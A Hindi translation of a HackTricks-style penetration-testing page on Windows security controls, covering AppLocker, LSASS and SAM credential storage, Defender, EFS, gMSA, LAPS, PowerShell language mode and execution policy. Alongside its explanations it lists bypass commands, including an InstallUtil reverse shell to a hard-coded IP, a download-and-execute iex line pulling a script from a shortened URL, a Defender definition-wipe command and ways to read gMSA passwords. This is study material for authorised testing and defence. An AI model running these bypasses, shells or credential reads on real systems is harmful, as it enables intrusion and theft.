# <span class="translation-source-anchor" id="windows-security-controls"></span>Windows सुरक्षा नियंत्रण

{{#include ../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="applocker-policy"></span>AppLocker नीति

एप्लिकेशन अनुमति-सूची स्वीकृत सॉफ़्टवेयर एप्लिकेशन या निष्पादन योग्य फ़ाइलों की एक सूची है, जिन्हें सिस्टम पर मौजूद रहने और चलने की अनुमति होती है। इसका उद्देश्य वातावरण को हानिकारक मैलवेयर और ऐसे अनधिकृत सॉफ़्टवेयर से सुरक्षित रखना है जो किसी संगठन की विशिष्ट व्यावसायिक आवश्यकताओं के अनुरूप नहीं होते।

[AppLocker](https://docs.microsoft.com/en-us/windows/security/threat-protection/windows-defender-application-control/applocker/what-is-applocker) Microsoft का **एप्लिकेशन अनुमति-सूची समाधान** है और सिस्टम प्रशासकों को इस पर नियंत्रण देता है कि उपयोगकर्ता **कौन-से एप्लिकेशन और फ़ाइलें चला सकते हैं**। यह निष्पादन योग्य फ़ाइलों, स्क्रिप्ट, Windows इंस्टॉलर फ़ाइलों, DLL, पैकेज किए गए ऐप्स और पैकेज किए गए ऐप इंस्टॉलर पर **सूक्ष्म नियंत्रण** प्रदान करता है।\
संगठनों में आम तौर पर **cmd.exe और PowerShell.exe को ब्लॉक** करना और कुछ निर्देशिकाओं में लिखने की पहुँच रोकना आम है, **लेकिन इन सभी उपायों को बायपास किया जा सकता है**।

### <span class="translation-source-anchor" id="check"></span>जाँच

जाँचें कि कौन-सी फ़ाइलें/एक्सटेंशन ब्लैकलिस्ट/व्हाइटलिस्ट में हैं:

```bash
Get-ApplockerPolicy -Effective -xml

Get-AppLockerPolicy -Effective | select -ExpandProperty RuleCollections

$a = Get-ApplockerPolicy -effective
$a.rulecollections
```

`Test-AppLockerPolicy` किसी विशिष्ट पहचान के लिए संभावित फ़ाइलों का AppLocker नीति के विरुद्ध मूल्यांकन करता है। उस खाते का परीक्षण करें जिसका टोकन पेलोड चलाएगा, क्योंकि नियम उपयोगकर्ताओं या समूहों को लक्षित कर सकते हैं; नियम जिन पथ, हैश और प्रकाशक मेटाडेटा से मेल खा सकते हैं, उनकी जाँच के लिए `Get-AppLockerFileInformation` भी उपयोगी है।<sup>[[5]](#references)</sup>

```powershell
$policy = Get-AppLockerPolicy -Effective
$user = [System.Security.Principal.WindowsIdentity]::GetCurrent().Name
Test-AppLockerPolicy -PolicyObject $policy -Path C:\Users\Public\payload.exe -User $user
Get-AppLockerFileInformation -Path C:\Users\Public\payload.exe | Format-List
```

अस्वीकृत परीक्षण परिणाम को लागू ब्लॉक मानने से पहले, उस नियम संग्रह का **प्रभावी प्रवर्तन मोड** और Application Identity सेवा जाँचें। `AuditOnly` नियमों का मूल्यांकन करता है, लेकिन फिर भी निष्पादन की अनुमति देता है, जबकि `NotConfigured` उस संग्रह में नियम मौजूद होने पर अक्षम होने के समान नहीं है।<sup>[[7]](#references)</sup> रुकी हुई `AppIDSvc` AppLocker के प्रवर्तन को रोकती है।<sup>[[9]](#references)</sup> ये जाँचें वास्तविक बायपास और ऐसी नीति में अंतर बताती हैं जिसने फ़ाइल को कभी ब्लॉक ही नहीं किया।

```powershell
(Get-AppLockerPolicy -Effective).RuleCollections | Select-Object CollectionType, EnforcementMode
Get-Service AppIDSvc
Get-AppLockerFileInformation -EventLog -EventType Audited -Statistics
```

नियंत्रित निष्पादन परीक्षण के लिए AppLocker इवेंट लॉग की तुलना करें: **8003/8006** का अर्थ है कि ऑडिट मोड में EXE/DLL या स्क्रिप्ट/MSI को ब्लॉक किया गया होता; **8004/8007** का अर्थ है कि उसे वास्तव में ब्लॉक किया गया। इच्छित निष्पादन पथ के समान फ़ाइल प्रकार और पहचान से परीक्षण करें।<sup>[[8]](#references)</sup>

इस रजिस्ट्री पथ में AppLocker द्वारा लागू किए गए कॉन्फ़िगरेशन और नीतियाँ मौजूद हैं, जिससे सिस्टम पर लागू नियमों के मौजूदा सेट की समीक्षा की जा सकती है:

- `HKLM\Software\Policies\Microsoft\Windows\SrpV2`

### <span class="translation-source-anchor" id="bypass"></span>बायपास

- AppLocker नीति को बायपास करने के लिए उपयोगी **लिखने योग्य फ़ोल्डर** : यदि AppLocker `C:\Windows\System32` या `C:\Windows` के अंदर किसी भी चीज़ को चलाने की अनुमति देता है, तो ऐसे **लिखने योग्य फ़ोल्डर** मौजूद हैं जिनका उपयोग आप **इसे बायपास करने** के लिए कर सकते हैं।

```
C:\Windows\System32\Microsoft\Crypto\RSA\MachineKeys
C:\Windows\System32\spool\drivers\color
C:\Windows\Tasks
C:\windows\tracing
```

- आमतौर पर **विश्वसनीय** [**"LOLBAS's"**](https://lolbas-project.github.io/) बाइनरी भी AppLocker को बायपास करने में उपयोगी हो सकती हैं।
- **खराब तरीके से लिखे गए नियमों को भी बायपास किया जा सकता है**
  - उदाहरण के लिए, **`<FilePathCondition Path="%OSDRIVE%*\allowed*"/>`**, आप कहीं भी **`allowed` नाम का फ़ोल्डर बना सकते हैं** और उसे अनुमति मिल जाएगी।
  - संगठन अक्सर **`%System32%\WindowsPowerShell\v1.0\powershell.exe` निष्पादन योग्य फ़ाइल को ब्लॉक करने** पर ध्यान देते हैं, लेकिन **अन्य** [**PowerShell निष्पादन योग्य फ़ाइलों के स्थान**](https://www.powershelladmin.com/wiki/PowerShell_Executables_File_System_Locations) को भूल जाते हैं, जैसे `%SystemRoot%\SysWOW64\WindowsPowerShell\v1.0\powershell.exe` या `PowerShell_ISE.exe`।
- सिस्टम पर पड़ने वाले अतिरिक्त भार और यह सुनिश्चित करने के लिए आवश्यक परीक्षण की मात्रा के कारण **DLL प्रवर्तन बहुत कम ही सक्षम किया जाता है**। इसलिए **DLL को बैकडोर के रूप में इस्तेमाल करने से AppLocker को बायपास करने में मदद मिलेगी**।
- आप किसी भी प्रक्रिया में [**ReflectivePick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) या [**SharpPick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) का उपयोग करके **Powershell** कोड चला सकते हैं और AppLocker को बायपास कर सकते हैं। अधिक जानकारी के लिए देखें: [https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode)।<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="credentials-storage"></span>क्रेडेंशियल संग्रहण

### <span class="translation-source-anchor" id="security-accounts-manager-sam"></span>सिक्योरिटी अकाउंट्स मैनेजर (SAM)

इस फ़ाइल में स्थानीय क्रेडेंशियल मौजूद हैं; पासवर्ड हैश किए हुए हैं।

### <span class="translation-source-anchor" id="local-security-authority-lsa---lsass"></span>लोकल सिक्योरिटी अथॉरिटी (LSA) - LSASS

इस सबसिस्टम की **मेमोरी** में **क्रेडेंशियल** (हैश किए हुए) **सहेजे** जाते हैं, ताकि सिंगल साइन-ऑन संभव हो सके।\
**LSA** स्थानीय **सुरक्षा नीति** (पासवर्ड नीति, उपयोगकर्ताओं की अनुमतियाँ...), **प्रमाणीकरण**, **एक्सेस टोकन** आदि का प्रबंधन करता है।\
स्थानीय लॉगिन के लिए, दी गई क्रेडेंशियल की **जाँच** **SAM** फ़ाइल में करना और डोमेन उपयोगकर्ता को प्रमाणित करने के लिए **डोमेन कंट्रोलर** से **संपर्क** करना LSA का काम है।

**क्रेडेंशियल** **LSASS प्रक्रिया** में **सहेजे** जाते हैं: Kerberos टिकट, NT और LM हैश, और आसानी से डिक्रिप्ट किए जा सकने वाले पासवर्ड।

### <span class="translation-source-anchor" id="lsa-secrets"></span>LSA सीक्रेट्स

LSA कुछ क्रेडेंशियल डिस्क पर सहेज सकता है:

- Active Directory के कंप्यूटर खाते का पासवर्ड (जब डोमेन कंट्रोलर उपलब्ध न हो)।
- Windows सेवाओं के खातों के पासवर्ड
- शेड्यूल किए गए कार्यों के पासवर्ड
- अन्य (IIS एप्लिकेशन के पासवर्ड...)

### NTDS.dit

यह Active Directory का डेटाबेस है। यह केवल डोमेन कंट्रोलर पर मौजूद होता है।

## <span class="translation-source-anchor" id="defender"></span>डिफेंडर

[**Microsoft Defender**](https://en.wikipedia.org/wiki/Microsoft_Defender) एक एंटीवायरस है, जो Windows 10 और Windows 11 तथा Windows Server के संस्करणों में उपलब्ध है। यह **`WinPEAS`** जैसे आम पेंटेस्टिंग टूल को **ब्लॉक** करता है। हालाँकि, इन **सुरक्षाओं को बायपास** करने के तरीके मौजूद हैं।

### <span class="translation-source-anchor" id="check-1"></span>जाँच

**Defender** की **स्थिति** जाँचने के लिए आप PS cmdlet **`Get-MpComputerStatus`** चला सकते हैं (यह जानने के लिए कि यह सक्रिय है या नहीं, **`RealTimeProtectionEnabled`** का मान देखें):

<pre class="language-powershell"><code class="lang-powershell">PS C:\> Get-MpComputerStatus

[...]
AntispywareEnabled              : True
AntispywareSignatureAge         : 1
AntispywareSignatureLastUpdated : 12/6/2021 10:14:23 AM
AntispywareSignatureVersion     : 1.323.392.0
AntivirusEnabled                : True
[...]
NISEnabled                      : False
NISEngineVersion                : 0.0.0.0
[...]
<strong>RealTimeProtectionEnabled       : True
</strong>RealTimeScanDirection           : 0
PSComputerName                  :
</code></pre>

इसकी गणना करने के लिए आप यह भी चला सकते हैं:

```bash
WMIC /Node:localhost /Namespace:\\root\SecurityCenter2 Path AntiVirusProduct Get displayName /Format:List
wmic /namespace:\\root\securitycenter2 path antivirusproduct
sc query windefend

#Delete all rules of Defender (useful for machines without internet access)
"C:\Program Files\Windows Defender\MpCmdRun.exe" -RemoveDefinitions -All
```

## <span class="translation-source-anchor" id="encrypted-file-system-efs"></span>एन्क्रिप्टेड फ़ाइल सिस्टम (EFS)

EFS फ़ाइलों को एन्क्रिप्शन के ज़रिए सुरक्षित करता है और इसके लिए **सममित कुंजी** का उपयोग करता है, जिसे **फ़ाइल एन्क्रिप्शन कुंजी (FEK)** कहा जाता है। यह कुंजी उपयोगकर्ता की **सार्वजनिक कुंजी** से एन्क्रिप्ट की जाती है और फ़ाइल के NTFS `$EFS` मेटाडेटा (`$LOGGED_UTILITY_STREAM`) में संग्रहीत होती है, किसी सामान्य `$DATA` वैकल्पिक डेटा स्ट्रीम में **नहीं**।<sup>[[10]](#references)</sup> जब डिक्रिप्शन की आवश्यकता होती है, उपयोगकर्ता के डिजिटल प्रमाणपत्र की संबंधित **निजी कुंजी** FEK को खोलती है। कॉन्फ़िगर किए गए डेटा रिकवरी एजेंट (DRA) के पास डेटा रिकवरी फ़ील्ड में FEK की एक अलग एन्क्रिप्टेड प्रति होती है।<sup>[[13]](#references)</sup>

**उपयोगकर्ता की पहल के बिना डिक्रिप्शन की स्थितियों** में शामिल हैं:

- जब फ़ाइलों या फ़ोल्डरों को किसी गैर-EFS फ़ाइल सिस्टम, जैसे [FAT32](https://en.wikipedia.org/wiki/File_Allocation_Table), पर ले जाया जाता है, तो वे अपने-आप डिक्रिप्ट हो जाते हैं।
- SMB/CIFS प्रोटोकॉल के ज़रिए नेटवर्क पर भेजी जाने वाली एन्क्रिप्टेड फ़ाइलें, प्रसारण से पहले डिक्रिप्ट हो जाती हैं।

यह एन्क्रिप्शन विधि फ़ाइल के स्वामी को एन्क्रिप्टेड फ़ाइलों तक **पारदर्शी पहुँच** देती है। हालाँकि, केवल स्वामी का पासवर्ड बदलकर लॉग इन करने से डिक्रिप्शन संभव नहीं होगा।

**मुख्य बातें**:

- EFS एक सममित FEK का उपयोग करता है, जिसे उपयोगकर्ता की सार्वजनिक कुंजी से एन्क्रिप्ट किया जाता है।
- FEK तक पहुँचने के लिए डिक्रिप्शन में उपयोगकर्ता की निजी कुंजी का उपयोग होता है।
- कुछ खास स्थितियों में, जैसे FAT32 पर कॉपी करने या नेटवर्क पर भेजने के दौरान, अपने-आप डिक्रिप्शन होता है।
- स्वामी बिना किसी अतिरिक्त चरण के एन्क्रिप्टेड फ़ाइलों तक पहुँच सकता है।

### <span class="translation-source-anchor" id="check-efs-info"></span>EFS की जानकारी जाँचें

`%APPDATA%\Microsoft\Protect` के आधार पर EFS के उपयोग का अनुमान न लगाएँ: इसमें Windows की कई सुविधाओं के लिए DPAPI मास्टर कुंजियाँ होती हैं।<sup>[[19]](#references)</sup> इसके बजाय, उपयोगकर्ता और रिकवरी प्रमाणपत्रों की सूची देखने के लिए एन्क्रिप्टेड फ़ाइल की जाँच `cipher /c "C:\path\file"` से करें। `cipher /e` और `cipher /d` उन प्रिंसिपल के लिए फ़ाइलों को एन्क्रिप्ट और डिक्रिप्ट करते हैं जिनके पास मेल खाती निजी कुंजी है।<sup>[[11]](#references)</sup>

### <span class="translation-source-anchor" id="decrypting-efs-files"></span>EFS फ़ाइलों को डिक्रिप्ट करना

अगर `cipher /c` में रिकवरी प्रमाणपत्र सूचीबद्ध है और आपके पास PFX में उसकी **मेल खाती DRA निजी कुंजी** है, तो उस PFX को वर्तमान उपयोगकर्ता के प्रमाणपत्र स्टोर में आयात करें, फिर फ़ाइल को डिक्रिप्ट करें।<sup>[[11]](#references)[[12]](#references)</sup> नया बनाया गया DRA प्रमाणपत्र पुरानी फ़ाइलों को डिक्रिप्ट नहीं कर सकता: फ़ाइल एन्क्रिप्ट किए जाने के समय उसकी सार्वजनिक कुंजी शामिल होनी चाहिए थी। केवल NTFS ACL पहुँच या खाते का पासवर्ड रीसेट करने से आवश्यक निजी कुंजी नहीं मिलती।<sup>[[13]](#references)</sup>

```cmd
cipher /c "C:\path\file"
certutil -user -importPFX My recovery.pfx
cipher /d "C:\path\file"
```

#### <span class="translation-source-anchor" id="being-authority-system"></span>Authority System बनना

इस तरीके के लिए ज़रूरी है कि **पीड़ित उपयोगकर्ता** होस्ट पर कोई **प्रक्रिया** **चला रहा हो**। ऐसा होने पर, `meterpreter` सत्र से आप उपयोगकर्ता के प्रोसेस टोकन का प्रतिरूपण कर सकते हैं (`incognito` से `impersonate_token`)। वैकल्पिक रूप से, आप उपयोगकर्ता की प्रक्रिया में `migrate` कर सकते हैं।

#### <span class="translation-source-anchor" id="knowing-the-users-password"></span>उपयोगकर्ता का पासवर्ड जानना

Mimikatz उपयोगकर्ता का प्रमाणपत्र और निजी कुंजी आयात कर सकता है, फिर EFS-सुरक्षित फ़ाइलों को डिक्रिप्ट करने के लिए उनका उपयोग कर सकता है।<sup>[[2]](#references)</sup>

{{#ref}}
https://github.com/gentilkiwi/mimikatz/wiki/howto-~-decrypt-EFS-files
{{#endref}}

## <span class="translation-source-anchor" id="group-managed-service-accounts-gmsa"></span>समूह-प्रबंधित सेवा खाते (gMSA)

Microsoft ने IT इन्फ्रास्ट्रक्चर में सेवा खातों के प्रबंधन को सरल बनाने के लिए **समूह-प्रबंधित सेवा खाते (gMSA)** विकसित किए। पारंपरिक सेवा खातों के विपरीत, जिनमें अक्सर "**पासवर्ड कभी समाप्त न हो**" सेटिंग सक्षम होती है, gMSA अधिक सुरक्षित और प्रबंधनीय समाधान प्रदान करते हैं:

- **स्वचालित पासवर्ड प्रबंधन**: gMSA एक जटिल, 240-बाइट पासवर्ड का उपयोग करते हैं, जो सामान्यतः हर 30 दिन में बदलता है। डोमेन नियंत्रक KDS कुंजी सामग्री का उपयोग करके इसे प्राप्त करते हैं, जिससे पासवर्ड को मैन्युअल रूप से अपडेट करने की आवश्यकता नहीं रहती।<sup>[[16]](#references)[[20]](#references)</sup>
- **बेहतर सुरक्षा**: इन खातों को लॉक नहीं किया जा सकता और इनका उपयोग इंटरैक्टिव लॉगिन के लिए नहीं किया जा सकता, जिससे उनकी सुरक्षा बढ़ती है।
- **एकाधिक होस्ट का समर्थन**: gMSA को कई होस्ट के बीच साझा किया जा सकता है, इसलिए वे कई सर्वरों पर चलने वाली सेवाओं के लिए आदर्श हैं।
- **शेड्यूल किए गए कार्यों की क्षमता**: प्रबंधित सेवा खातों के विपरीत, gMSA शेड्यूल किए गए कार्य चलाने का समर्थन करते हैं।
- **SPN प्रबंधन को सरल बनाना**: कंप्यूटर के sAMaccount विवरण या DNS नाम में बदलाव होने पर सिस्टम सेवा प्रिंसिपल नाम (SPN) को स्वचालित रूप से अपडेट करता है, जिससे SPN प्रबंधन सरल हो जाता है।

डोमेन नियंत्रक, KDS से प्राप्त पासवर्ड सामग्री के आधार पर, पढ़ने के अनुरोध पर LDAP विशेषता _**msDS-ManagedPassword**_ तैयार करता है; यह मान अलग से संग्रहीत पासवर्ड नहीं है। यह सामान्यतः हर 30 दिन में बदलता है।<sup>[[20]](#references)</sup> लौटाया गया [MSDS-MANAGEDPASSWORD_BLOB](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/a9019740-3d73-46ef-a9ae-3ea8eb86ac2e) **एन्क्रिप्ट किया हुआ पासवर्ड नहीं** है: इसके `CurrentPassword` फ़ील्ड में स्पष्ट-पाठ पासवर्ड होता है।<sup>[[14]](#references)</sup> पहुँच की जाँच `msDS-GroupMSAMembership` के आधार पर की जाती है, इसलिए पुनर्प्राप्ति की अनुमति दिया गया कोई भी प्रिंसिपल इसके दायरे में आता है, सिर्फ़ व्यवस्थापक या सेवा होस्ट ही नहीं।<sup>[[15]](#references)</sup> LDAP कनेक्शन को गोपनीयता सुनिश्चित करनी चाहिए, उदाहरण के लिए LDAPS या SASL sealing के माध्यम से।<sup>[[20]](#references)</sup>

KDS रूट-कुंजी उजागर होने के बाद ऑफ़लाइन पासवर्ड प्राप्त करने के लिए, [Golden gMSA/dMSA](active-directory-methodology/golden-dmsa-gmsa.md) देखें।

![https://cube0x0.github.io/Relaying-for-gMSA/](../images/asd1.png)<sup>[[3]](#references)</sup>

आप यह पासवर्ड [**GMSAPasswordReader**](https://github.com/rvazarkar/GMSAPasswordReader)**:** से पढ़ सकते हैं

```
/GMSAPasswordReader --AccountName jkohler
```

[**इस पोस्ट में अधिक जानकारी पाएँ**](https://cube0x0.github.io/Relaying-for-gMSA/)<sup>[[3]](#references)</sup>

साथ ही, [यह वेब पेज](https://cube0x0.github.io/Relaying-for-gMSA/) भी देखें, जिसमें **NTLM रिले हमला** करके **पढ़ने** के लिए **पासवर्ड** , **gMSA** का।<sup>[[3]](#references)</sup>

## LAPS

गणना करते समय **विरासती Microsoft LAPS** और मूल **Windows LAPS** कार्यान्वयन के बीच अंतर पहचानें। Windows LAPS, 11 अप्रैल 2023 के Windows अपडेट में जारी किया गया था और यह प्रबंधित स्थानीय व्यवस्थापक पासवर्ड का बैकअप **Windows Server Active Directory** या **Microsoft Entra ID** में रख सकता है। AD-आधारित परिनियोजनों में यह अतिरिक्त रूप से पासवर्ड एन्क्रिप्ट कर सकता है, एन्क्रिप्ट किए गए पासवर्ड का इतिहास बनाए रख सकता है और डोमेन नियंत्रक का DSRM पासवर्ड प्रबंधित कर सकता है। डाउनलोड किया जा सकने वाला विरासती MSI नए Windows संस्करणों में अप्रचलित है, हालाँकि Windows LAPS विरासती-अनुकरण मोड में काम कर सकता है।<sup>[[6]](#references)</sup>

क्योंकि legacy Microsoft LAPS और Windows LAPS अलग-अलग कार्यान्वयन हैं, इसलिए विशेषता या cmdlet-विशिष्ट हमले लागू करने से पहले पता करें कि कौन-सा इस्तेमाल किया गया है। लिंक किया गया पृष्ठ इन प्रक्रियाओं को यहाँ दोहराए बिना खोज, ACL गणना, पुनर्प्राप्ति, समाप्ति में बदलाव और ऑफ़लाइन रिकवरी को कवर करता है।<sup>[[6]](#references)</sup>

{{#ref}}
active-directory-methodology/laps.md
{{#endref}}

## <span class="translation-source-anchor" id="ps-constrained-language-mode"></span>PS सीमित भाषा मोड

PowerShell [**सीमित भाषा मोड**](https://devblogs.microsoft.com/powershell/powershell-constrained-language-mode/) **कई ऐसी सुविधाओं को लॉक कर देता है** जो PowerShell का प्रभावी ढंग से उपयोग करने के लिए आवश्यक हैं, जैसे COM ऑब्जेक्ट को ब्लॉक करना, केवल अनुमोदित .NET प्रकारों की अनुमति देना, XAML-आधारित वर्कफ़्लो, PowerShell क्लास और अन्य सुविधाएँ।

### <span class="translation-source-anchor" id="check-2"></span>**जाँचें**

```bash
$ExecutionContext.SessionState.LanguageMode
#Values could be: FullLanguage or ConstrainedLanguage
```

### <span class="translation-source-anchor" id="bypass-1"></span>बायपास

`powershell.exe -Version 2` केवल उन होस्ट पर पुराना संस्करण अपनाने का तरीका था जिनमें वैकल्पिक PowerShell 2 इंजन इंस्टॉल था। यह अपडेट किए गए Windows 11 24H2 या Windows Server 2025 में अब शामिल नहीं है; इसे मौजूदा CLM बायपास न मानें।<sup>[[17]](#references)</sup> ऐप्लिकेशन नियंत्रण के अंतर्गत, PowerShell अविश्वसनीय कोड को सीमित भाषा में चलाता है, जबकि नीति-विश्वसनीय स्क्रिप्ट पूर्ण भाषा में चल सकती हैं।<sup>[[18]](#references)</sup>

पुराने कॉन्फ़िगरेशन के लिए, आप [**PSByPassCLM**](https://github.com/padovah4ck/PSByPassCLM) इस्तेमाल कर सकते हैं।\
इसे संकलित करने के लिए आपको शायद **संदर्भ जोड़ना** **होगा** _**एक संदर्भ जोड़ें**_ -> _ब्राउज़ करें_ ->_ब्राउज़ करें_ -> जोड़ें `C:\Windows\Microsoft.NET\assembly\GAC_MSIL\System.Management.Automation\v4.0_3.0.0.0\31bf3856ad364e35\System.Management.Automation.dll` और **प्रोजेक्ट को .Net4.5 में बदलें**।

#### <span class="translation-source-anchor" id="direct-bypass"></span>सीधा बायपास:

```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe /logfile= /LogToConsole=true /U c:\temp\psby.exe
```

#### <span class="translation-source-anchor" id="reverse-shell"></span>रिवर्स शेल:

```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe /logfile= /LogToConsole=true /revshell=true /rhost=10.10.13.206 /rport=443 /U c:\temp\psby.exe
```

आप किसी भी प्रक्रिया में Powershell कोड **चलाने** और सीमित मोड को बायपास करने के लिए [**ReflectivePick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) या [**SharpPick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) इस्तेमाल कर सकते हैं। अधिक जानकारी के लिए देखें: [https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode)।<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="ps-execution-policy"></span>PS निष्पादन नीति

डिफ़ॉल्ट रूप से यह **प्रतिबंधित.** पर सेट होती है। इस नीति को बायपास करने के मुख्य तरीके:<sup>[[4]](#references)</sup>

```bash
1º Just copy and paste inside the interactive PS console
2º Read en Exec
Get-Content .runme.ps1 | PowerShell.exe -noprofile -
3º Read and Exec
Get-Content .runme.ps1 | Invoke-Expression
4º Use other execution policy
PowerShell.exe -ExecutionPolicy Bypass -File .runme.ps1
5º Change users execution policy
Set-Executionpolicy -Scope CurrentUser -ExecutionPolicy UnRestricted
6º Change execution policy for this session
Set-ExecutionPolicy Bypass -Scope Process
7º Download and execute:
powershell -nop -c "iex(New-Object Net.WebClient).DownloadString('http://bit.ly/1kEgbuH')"
8º Use command switch
Powershell -command "Write-Host 'My voice is my passport, verify me.'"
9º Use EncodeCommand
$command = "Write-Host 'My voice is my passport, verify me.'" $bytes = [System.Text.Encoding]::Unicode.GetBytes($command) $encodedCommand = [Convert]::ToBase64String($bytes) powershell.exe -EncodedCommand $encodedCommand
```

और जानकारी [यहाँ](https://blog.netspi.com/15-ways-to-bypass-the-powershell-execution-policy/) मिल सकती है<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="security-support-provider-interface-sspi"></span>सिक्योरिटी सपोर्ट प्रोवाइडर इंटरफ़ेस (SSPI)

यह उपयोगकर्ताओं को प्रमाणित करने के लिए इस्तेमाल किया जा सकने वाला API है।

SSPI उन दो मशीनों के लिए उपयुक्त प्रोटोकॉल खोजने का काम करता है जो संचार करना चाहती हैं। इसके लिए Kerberos पसंदीदा तरीका है। फिर SSPI तय करेगा कि कौन-सा प्रमाणीकरण प्रोटोकॉल इस्तेमाल किया जाएगा; इन प्रमाणीकरण प्रोटोकॉल को सिक्योरिटी सपोर्ट प्रोवाइडर (SSP) कहा जाता है, ये प्रत्येक Windows मशीन में DLL के रूप में मौजूद होते हैं और संचार करने के लिए दोनों मशीनों को एक ही SSP का समर्थन करना चाहिए।

### <span class="translation-source-anchor" id="main-ssps"></span>मुख्य SSPs

- **Kerberos**: पसंदीदा विकल्प
  - %windir%\Windows\System32\kerberos.dll
- **NTLMv1** और **NTLMv2**: संगतता के कारण
  - %windir%\Windows\System32\msv1_0.dll
- **Digest**: वेब सर्वर और LDAP, MD5 हैश के रूप में पासवर्ड
  - %windir%\Windows\System32\Wdigest.dll
- **Schannel**: SSL और TLS
  - %windir%\Windows\System32\Schannel.dll
- **Negotiate**: इसका उपयोग इस्तेमाल किए जाने वाले प्रोटोकॉल (Kerberos या NTLM; डिफ़ॉल्ट Kerberos है) पर बातचीत करने के लिए किया जाता है
  - %windir%\Windows\System32\lsasrv.dll

#### <span class="translation-source-anchor" id="the-negotiation-could-offer-several-methods-or-only-one"></span>बातचीत में कई तरीके या केवल एक तरीका प्रस्तावित किया जा सकता है।

## <span class="translation-source-anchor" id="uac---user-account-control"></span>UAC - उपयोगकर्ता खाता नियंत्रण

[उपयोगकर्ता खाता नियंत्रण (UAC)](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/how-user-account-control-works) एक ऐसी सुविधा है जो **उच्च विशेषाधिकार वाली गतिविधियों के लिए सहमति का संकेत** देती है।

{{#ref}}
authentication-credentials-uac-and-efs/uac-user-account-control.md
{{#endref}}




## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [AppLocker को बायपास करना और PowerShell के प्रतिबंधित भाषा मोड को दरकिनार करना](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode)
- [2] [कैसे करें ~ EFS फ़ाइलों को डिक्रिप्ट करना](https://github.com/gentilkiwi/mimikatz/wiki/howto-~-decrypt-EFS-files)
- [3] [gMSA के लिए रिले करना](https://cube0x0.github.io/Relaying-for-gMSA/)
- [4] [PowerShell निष्पादन नीति को बायपास करने के 15 तरीके](https://blog.netspi.com/15-ways-to-bypass-the-powershell-execution-policy/)
- [5] [AppLocker Windows PowerShell cmdlets का उपयोग करें](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/applocker/use-the-applocker-windows-powershell-cmdlets)
- [6] [Windows LAPS का अवलोकन](https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-overview)
- [7] [AppLocker नियमों के साथ काम करना](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/applocker/working-with-applocker-rules)
- [8] [AppLocker के साथ इवेंट व्यूअर का उपयोग करना](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/applocker/using-event-viewer-with-applocker)
- [9] [AppLocker प्रक्रियाएँ और अंतःक्रियाएँ](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/applocker/applocker-processes-and-interactions)
- [10] [फ़ाइल स्ट्रीम (स्थानीय फ़ाइल सिस्टम)](https://learn.microsoft.com/en-us/windows/win32/fileio/file-streams)
- [11] [Cipher कमांड](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/cipher)
- [12] [Certutil कमांड](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/certutil)
- [13] [रिकवरी एजेंट की EFS निजी कुंजी का बैकअप लें](https://learn.microsoft.com/en-us/troubleshoot/windows-server/certificates-and-public-key-infrastructure-pki/back-up-recovery-agent-efs-private-key)
- [14] [MSDS-MANAGEDPASSWORD_BLOB](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/a9019740-3d73-46ef-a9ae-3ea8eb86ac2e)
- [15] [ms-DS-GroupMSAMembership विशेषता](https://learn.microsoft.com/en-us/windows/win32/adschema/a-msds-groupmsamembership)
- [16] [सुरक्षित समूह प्रबंधित सेवा खाते](https://learn.microsoft.com/en-us/entra/architecture/service-accounts-group-managed)
- [17] [Windows क्लाइंट से हटाई गई सुविधाएँ](https://learn.microsoft.com/en-us/windows/whats-new/removed-features)
- [18] [PowerShell को सुरक्षित करने के लिए App Control का उपयोग करें](https://learn.microsoft.com/en-us/powershell/scripting/security/app-control/application-control)
- [19] [इवेंट 4693 और DPAPI मास्टर कुंजियाँ](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4693)
- [20] [msDS-ManagedPassword का निर्माण](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/9cd2fc5e-7305-4fb8-b233-2a60bc3eec68)
{{#include ../banners/hacktricks-training.md}}
